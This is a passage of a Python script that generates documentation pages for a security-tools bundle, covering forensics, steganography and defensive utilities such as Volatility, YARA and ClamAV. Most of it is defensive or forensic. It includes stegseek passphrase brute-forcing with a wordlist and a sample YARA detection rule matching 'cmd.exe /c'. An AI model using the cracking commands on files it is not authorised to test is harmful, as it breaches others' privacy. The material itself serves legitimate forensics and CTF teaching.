possible. A fully hardened binary needs a leak-based approach.
Docs: checksec --help · https://github.com/slimm609/checksec.sh""")

TOOLS["binwalk"] = dict(pkg="binwalk", title="binwalk — firmware & file carving", oneliner="Finds and extracts files/filesystems embedded inside a blob.", body="""\
binwalk scans a file for embedded files, archives and filesystems by signature, and can
extract them. It is the standard tool for firmware analysis and for pulling hidden data
out of images in forensics and stego challenges.

  binwalk firmware.bin                           # list embedded signatures/offsets
  binwalk -e firmware.bin                        # extract known embedded files
  binwalk -Me firmware.bin                        # recursively extract (matryoshka)
  binwalk --dd='.*' firmware.bin                 # carve out every detected chunk
  binwalk -E firmware.bin                        # entropy analysis (spot encryption/compression)
  binwalk -A firmware.bin                        # scan for executable opcodes/architecture

Extracted contents land in _firmware.bin.extracted/. High flat entropy suggests
encryption/compression; a jump to high entropy can mark where a payload hides. For stego,
`binwalk -e image.png` often reveals an appended archive.
Docs: binwalk --help · https://github.com/ReFirmLabs/binwalk""")

# ============================ FORENSICS ============================
TOOLS["sleuthkit"] = dict(pkg="sleuthkit", title="The Sleuth Kit — disk forensics", oneliner="Command-line tools to analyse disk images and recover files.", body="""\
The Sleuth Kit (TSK) is a set of CLI tools for analysing disk images: list partitions,
walk the filesystem, recover deleted files, and build a timeline. Work on an image, never
the original disk. (Autopsy is its GUI.)

  mmls disk.img                                  # show the partition layout + offsets
  fsstat -o 2048 disk.img                        # filesystem details for a partition
  fls -o 2048 -r disk.img                        # list files recursively (* = deleted)
  fls -o 2048 disk.img 5                          # list the contents of inode 5 (a dir)
  icat -o 2048 disk.img 134 > recovered.bin       # extract the file at inode 134
  tsk_recover -o 2048 disk.img ./out              # dump all files to a folder
  mactime -b bodyfile > timeline.csv              # build a timeline from fls -m output

The -o offset comes from mmls (sectors). 'fls' entries marked with * are deleted; recover
them by inode with 'icat'. Hash the image first and record it, to prove you did not alter
evidence.
Docs: man fls · https://sleuthkit.org/sleuthkit/docs.php""")

TOOLS["volatility3"] = dict(pkg="volatility3", title="Volatility 3 — memory forensics", oneliner="Analyses a RAM capture: processes, network, injected code, secrets.", body="""\
Volatility 3 analyses a memory dump to reveal what disk forensics cannot: running and
hidden processes, network connections, loaded modules, injected code, command history and
sometimes passwords/keys. Essential in incident response.

  vol -f mem.raw windows.info                    # identify the OS/build of the capture
  vol -f mem.raw windows.pslist                  # running processes
  vol -f mem.raw windows.pstree                  # processes as a tree (spot odd parents)
  vol -f mem.raw windows.psscan                  # also find hidden/terminated processes
  vol -f mem.raw windows.netstat                 # network connections
  vol -f mem.raw windows.cmdline                 # command lines of each process
  vol -f mem.raw windows.malfind                 # find injected/hidden code
  vol -f mem.raw windows.dumpfiles --pid 1234    # extract files mapped by a process
  vol -f mem.raw linux.pslist                    # Linux captures use linux.* plugins

Start with windows.info (or linux.*) to confirm the profile, then pslist/pstree, then
malfind for injection. A process whose parent makes no sense is a classic red flag.
Docs: vol -h · https://volatility3.readthedocs.io/""")

TOOLS["foremost"] = dict(pkg="foremost", title="foremost — file carving by header", oneliner="Recovers files from an image or blob by their signatures.", body="""\
foremost carves files out of a disk image, memory dump or arbitrary blob by recognising
file headers/footers — ignoring the filesystem entirely. Great for recovering deleted
files and for pulling embedded files in forensics/stego.

  foremost -i disk.img -o out                    # carve all supported types into out/
  foremost -t jpg,png,pdf -i disk.img -o out      # only these types
  foremost -t all -i capture.raw -o out           # everything (also works on blobs/images)
  foremost -v -i disk.img -o out                  # verbose

Recovered files are grouped by type under out/, with an audit.txt summary. Types and
signatures are configurable in /etc/foremost.conf. scalpel is a faster alternative with
the same idea.
Docs: man foremost""")

TOOLS["scalpel"] = dict(pkg="scalpel", title="scalpel — fast file carver", oneliner="High-performance header/footer file carving; configurable patterns.", body="""\
scalpel carves files by header/footer like foremost but is faster and fully driven by a
config file of patterns, so you can add custom signatures. Use it on large images where
foremost is slow, or when you need a bespoke pattern.

  # 1) Edit /etc/scalpel/scalpel.conf and uncomment the file types you want (jpg, pdf, zip...)
  scalpel -c /etc/scalpel/scalpel.conf -o out disk.img     # carve into out/
  scalpel -c myrules.conf -o out capture.raw               # custom rules
  scalpel -b -c /etc/scalpel/scalpel.conf -o out disk.img  # carve with full context

Nothing is carved until you enable types in the conf (it ships all-commented). Add a
custom line `ext y SIZE HEADER FOOTER` for a bespoke signature. Output + audit go to out/.
Docs: man scalpel""")

TOOLS["exiftool"] = dict(pkg="perl-image-exiftool", title="ExifTool — metadata reader/writer", oneliner="Reads (and edits) metadata in images, documents and media.", body="""\
ExifTool reads and writes metadata across images, PDFs, office docs and media: GPS
coordinates, camera, author, timestamps, software — and sometimes data hidden in custom
fields. A staple of OSINT, forensics and stego.

  exiftool photo.jpg                             # dump all metadata
  exiftool -gps:all photo.jpg                     # just GPS location
  exiftool -a -u -g1 file.pdf                     # all tags, incl. unknown, grouped
  exiftool -Comment -UserComment image.png        # read specific (stego-favourite) fields
  exiftool *.jpg -csv > meta.csv                  # tabulate a folder's metadata
  exiftool -all= clean.jpg                        # STRIP all metadata (privacy)
  exiftool -Comment='hidden' out.jpg              # write a field (demonstrates hiding data)

GPS tags geolocate a photo; author/software tags attribute a document. In stego
challenges, check Comment/UserComment and any odd custom tags first. -all= scrubs
metadata before you publish a file.
Docs: man exiftool · https://exiftool.org/""")

TOOLS["yara"] = dict(pkg="yara", title="YARA — pattern matching for malware", oneliner="Writes and runs rules that match files/memory by content patterns.", body="""\
YARA matches files (and process memory) against rules you write — strings, byte patterns,
and conditions. It is how analysts and defenders describe and hunt malware families, and
how you triage a pile of unknown files. Bridges offence and defence.

  yara rules.yar suspicious.bin                  # match one file against a ruleset
  yara -r rules.yar /samples/                    # recurse a directory
  yara rules.yar -p 1234                         # scan a running process by PID
  yara -s rules.yar file.bin                     # show which strings matched
  yara -m rules.yar file.bin                     # show matching rule metadata

A minimal rule:
  rule FindsEvil {
    strings: $a = "cmd.exe /c" ascii  $b = { 6A 40 68 00 30 }
    condition: $a or $b
  }

Grab community rulesets (e.g. YARA-Rules, Florian Roth's signature-base) to scan with,
then write your own for patterns specific to your case. Pairs with volatility (yarascan)
for memory.
Docs: yara -h · https://yara.readthedocs.io/""")

# ============================ STEGO ============================
TOOLS["zsteg"] = dict(pkg="zsteg", title="zsteg — PNG/BMP steganography detector", oneliner="Finds data hidden in the bit planes of PNG and BMP images.", body="""\
zsteg detects data hidden in PNG and BMP images via LSB (least-significant-bit) and other
bit-plane tricks — the most common image-stego method in CTFs. It tries many channel/bit
combinations automatically.

  zsteg image.png                                # try common LSB/bit-plane extractions
  zsteg -a image.png                             # try ALL known methods (thorough)
  zsteg -E b1,rgb,lsb,xy image.png               # extract one specific channel to stdout
  zsteg -E b1,rgb,lsb,xy image.png > out.bin      # save that extraction
  zsteg --all image.bmp | grep -i -E 'text|flag|zip|PK'  # scan results for payloads

Run `-a` first; it prints promising hits (readable text, file signatures like 'PK' for
zip). Then re-extract that exact method with -E to a file. Only works on PNG/BMP; for JPEG
use stegseek/outguess.
Docs: zsteg --help · https://github.com/zed-0xff/zsteg""")

TOOLS["stegseek"] = dict(pkg="stegseek", title="stegseek — steghide cracker", oneliner="Brute-forces the passphrase of steghide-hidden data, very fast.", body="""\
stegseek cracks files hidden with steghide (the common JPEG/WAV stego tool) by racing a
wordlist against the passphrase — thousands of times faster than steghide's own brute
force. If a challenge hints at steghide + a password, this is the tool.

  stegseek image.jpg rockyou.txt                 # crack the passphrase and extract
  stegseek image.jpg rockyou.txt out.txt         # write the recovered payload to out.txt
  stegseek --crack image.jpg wordlist.txt        # explicit crack mode
  stegseek --seed image.jpg                       # detect a steghide 'seed' without a wordlist

On success it recovers the passphrase and writes the embedded file. If it fails, the data
may use a different tool (try zsteg for PNG, outguess, or binwalk for appended archives).
Docs: stegseek --help · https://github.com/RickdeJager/stegseek""")

TOOLS["outguess"] = dict(pkg="outguess", title="outguess — JPEG steganography", oneliner="Hides and extracts data in JPEGs; try it when steghide fails.", body="""\
outguess embeds and extracts data in JPEG images using a different scheme from steghide.
In a stego challenge where steghide/stegseek come up empty on a JPEG, outguess is the
next thing to try (with or without a key).

  outguess -r image.jpg out.txt                  # extract hidden data to out.txt
  outguess -k 'secret' -r image.jpg out.txt       # extract with a known key
  outguess -k 'secret' -d msg.txt cover.jpg out.jpg   # embed msg.txt into cover.jpg

Extraction is -r (retrieve); embedding is -d (data) into a cover image. If you don't know
the key, try without -k first, then common/known keys. Combine with exiftool/binwalk to
rule out simpler hiding first.
Docs: man outguess""")

TOOLS["stegsolve"] = dict(pkg="stegsolve", title="Stegsolve — visual image stego analyser", oneliner="GUI that views an image's colour planes and bit layers.", body="""\
Stegsolve (Java GUI) flips an image through its colour channels and bit planes so hidden
images or text pop out visually. It also extracts data by plane and compares images. The
fast visual complement to zsteg's brute force.

  stegsolve                                      # launch; File -> Open your image
  # Then: use the < > arrows to cycle through views:
  #   - each RGB/alpha bit plane (hidden pictures often appear in a single LSB plane)
  #   - 'Data Extract' to pull specific bit planes to a file
  #   - 'Image Combine' to XOR/diff two images
  #   - 'Frame Browser' for multi-frame GIFs

Cycling the bit planes by eye catches things automated tools miss; when a plane reveals
structure, use Data Extract (or zsteg -E) to pull it out. Great for 'look at the picture'
style challenges.
Docs: https://github.com/zardus/ctf-tools (stegsolve)""")

# ============================ DEFENSE ============================
TOOLS["lynis"] = dict(pkg="lynis", title="Lynis — system hardening auditor", oneliner="Audits a Linux system's configuration and scores its hardening.", body="""\
Lynis audits a running Linux/Unix system against hardening best practices — accounts,
services, firewall, SSH, kernel settings, logging — and prints warnings, suggestions and
a hardening index. Run it on your own machine to see, and fix, what an attacker would find.

  sudo lynis audit system                        # full system audit
  sudo lynis audit system --quick                # skip interactive pauses
  sudo lynis audit system --tests-from-group authentication,ssh   # only some categories
  sudo lynis show groups                          # list test categories
  sudo lynis audit system --pentest              # non-privileged view (what a local user sees)

Read the 'Warnings' and 'Suggestions' at the end and the hardening index. Details and the
reasoning for each finding go to /var/log/lynis.log; machine-readable data to
/var/log/lynis-report.dat. Re-run after fixes to watch the score climb.
Docs: man lynis · https://cisofy.com/lynis/""")

TOOLS["chkrootkit"] = dict(pkg="chkrootkit", title="chkrootkit — rootkit detector", oneliner="Checks a Linux system for signs of known rootkits.", body="""\
chkrootkit scans the local system for signatures of known rootkits and common signs of
compromise: trojaned binaries, hidden processes, suspicious log deletions, interfaces in
promiscuous mode. A quick second opinion when you suspect a host is owned.

  sudo chkrootkit                                # run all checks
  sudo chkrootkit -q                             # quiet: only show INFECTED/suspicious
  sudo chkrootkit -l                             # list the available tests
  sudo chkrootkit | grep -i -E 'INFECTED|suspicious'   # focus on hits

'INFECTED' is a strong signal but can be a false positive (and a good rootkit can hide
from it) — corroborate with rkhunter, a memory capture (volatility), and offline analysis
before concluding. Best run from known-good/read-only media on a suspect host.
Docs: man chkrootkit""")

TOOLS["clamav"] = dict(pkg="clamav", title="ClamAV — open-source antivirus", oneliner="Signature-based malware scanner for files and directories.", body="""\
ClamAV is an open-source antivirus engine: update its signature database, then scan files
or trees for known malware. Useful for triaging downloads, mail attachments, uploaded
files on a server, and samples in a lab.

  sudo freshclam                                 # update the virus signature database first
  clamscan file.bin                              # scan a single file
  clamscan -r -i /home/user/Downloads            # recurse; -i shows only infected files
  clamscan -r --remove /tmp/quarantine           # delete infected files (careful!)
  clamscan -r --move=/tmp/quarantine /srv/uploads  # quarantine instead of delete
  clamdscan file.bin                             # scan via the background daemon (faster)

Always `freshclam` first or detection is stale. Signature AV misses novel/obfuscated
malware — combine with YARA rules and behavioural analysis. --remove is destructive;
prefer --move to quarantine.
Docs: man clamscan · https://docs.clamav.net/""")


# ----------------------------------------------------------------- render
def tool_topics(name):
    return [slug for slug, (_t, _i, _w, tools) in TOPICS.items() if name in tools]


def validate():
    errs = []
    used = set()
    for slug, (_t, _i, _w, tools) in TOPICS.items():
        for n in tools:
            used.add(n)
            if n not in TOOLS:
                errs.append(f"topic {slug}: tool '{n}' has no TOOLS entry")
    for n in TOOLS:
        if n not in used:
            errs.append(f"tool '{n}' is in TOOLS but no topic lists it")
    if errs:
        raise SystemExit("gen_sec validation failed:\n  " + "\n  ".join(errs))


def write(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as f:
        f.write(text)


def render(out):
    validate()
    guides, tools = os.path.join(out, "guides"), os.path.join(out, "tools")

    # per-tool files (the "how to use THIS tool" documents)
    for name, d in sorted(TOOLS.items()):
        topics = ", ".join(tool_topics(name))
        body = (
            f"{BANNER}\n\n"
            f"# {d['title']}\n"
            f"package: {d['pkg']}   ·   run it: {name}   ·   topics: {topics}\n\n"
            f"{d['oneliner']}\n\n"
            f"{d['body']}\n"
            f"\n--------------------------------------------------------------------------------\n"
            f"Only against systems you own or are authorised to test. See `monodot-sec ethics`.\n"
        )
        write(os.path.join(tools, f"{name}.md"), body)

    # per-topic guides (overview + which tools; NO how-to — that's in tools/)
    order = list(TOPICS)
    for slug, (title, intro, workflow, tlist) in TOPICS.items():
        lines = [f"# {title}", "", intro, "", "## Typical workflow", ""]
        lines += [f"{i+1}. {step}" for i, step in enumerate(workflow)]
        lines += ["", "## Tools in this topic", ""]
        for n in tlist:
            lines.append(f"- **{n}** — {TOOLS[n]['oneliner']}")
        lines += ["",
                  "For how to USE any tool above, open its own page (not this guide):",
                  "",
                  f"    monodot-sec tool <name>        e.g. monodot-sec tool {tlist[0]}",
                  "",
                  "--------------------------------------------------------------------------------",
                  "Authorised testing only. `monodot-sec ethics` for the rules of the road."]
        write(os.path.join(guides, f"{slug}.md"), "\n".join(lines) + "\n")

    # ethics / banner file
    write(os.path.join(out, "ETHICS.txt"), BANNER + "\n")

    # package list (dedup by package; one package may provide several tools)
    pkgs = sorted({d["pkg"] for d in TOOLS.values()})
    write(os.path.join(out, "packages.txt"),
          "# monodot security tools — pacman packages (some need the [blackarch] repo)\n"
          + "\n".join(pkgs) + "\n")

    # index the monodot-sec program reads
    index = {
        "topics": {slug: {"title": TOPICS[slug][0],
                          "oneliner": TOPICS[slug][1].split(".")[0] + ".",
                          "tools": TOPICS[slug][3]} for slug in order},
        "tools": {n: {"title": TOOLS[n]["title"], "pkg": TOOLS[n]["pkg"],
                     "oneliner": TOOLS[n]["oneliner"], "topics": tool_topics(n)}
                  for n in sorted(TOOLS)},
    }
    write(os.path.join(out, "index.json"), json.dumps(index, indent=1) + "\n")

    print(f"wrote {len(TOPICS)} guides, {len(TOOLS)} tool pages, {len(pkgs)} packages -> {out}")


if __name__ == "__main__":
    render(sys.argv[1] if len(sys.argv) > 1 else "build")
